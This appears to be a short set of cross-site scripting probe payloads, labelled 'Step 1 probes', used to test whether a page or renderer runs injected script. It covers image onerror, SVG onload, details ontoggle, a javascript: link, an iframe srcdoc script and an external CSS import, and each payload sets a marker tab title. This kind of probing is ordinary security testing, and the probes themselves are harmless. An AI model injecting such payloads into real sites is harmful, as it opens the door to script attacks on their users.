Step 1 probes. Each sets the tab title to its marker if it runs.

<img src=x onerror="document.title='KCXSS-2';console.log('KCXSS-2',document.domain)">

<svg onload="document.title='KCXSS-3';console.log('KCXSS-3',document.domain)"></svg>

<details open ontoggle="document.title='KCXSS-4';console.log('KCXSS-4',document.domain)"><summary>v4</summary>x</details>

<a href="javascript:document.title='KCXSS-5'">v5 click me</a>

<iframe srcdoc="<script>parent.document.title='KCXSS-6'</script>"></iframe>

<style>@import url(https://example.com/kcxss7.css);</style>
